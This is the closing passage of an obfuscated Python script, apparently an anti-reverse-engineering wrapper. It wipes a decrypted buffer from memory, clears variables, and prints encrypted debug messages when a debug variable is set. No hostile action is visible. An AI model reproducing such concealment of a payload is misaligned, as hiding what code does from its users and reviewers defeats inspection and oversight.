   _cw3.memset((_cw3.c_char*len(_jangandibongkar97)).from_buffer(_jangandibongkar97),0,len(_jangandibongkar97))
 except:pass
 del _siapasih54,_jangandibongkar97;_gc.collect()
except SystemExit as _e:_sys.exit(_e.code)
except Exception as _e:
 if _os.environ.get("OBF_DEBUG","0")=="1":
  import traceback
  print("="*55)
  print(_protectedbro71('6d3e30b81f7e728e4bb37cf76c2f0dfc623f20ab0310709d49a616'))
  print(f"  Type : {type(_e).__name__}")
  print(f"  Value: {_e}")
  traceback.print_exc()
  print("="*55)
  print(_protectedbro71('6d3e30b81f7e7dbf63970cc0570130b4162937bd0712629b28ad158c1c3d63e11617138c233256be28865ecc510528af5f551e90233a52a4'))
  print(_protectedbro71('6d3e30b81f7e7dbf63970cc0570130b4162937ac171a769e28ad158c1c3d63e11617138c233256be2892458355013ab0591b16d0313d45bf78820cc2560c2a'))
  print(_protectedbro71('6d3e30b81f7e62b87c834783560524ba570f1e8b787e47b77b8245c8440e63a85f1e1394623f53b7288243cc49402ab25c1f198c2b7e56bd7c9f4a'))
 _sys.exit(9)
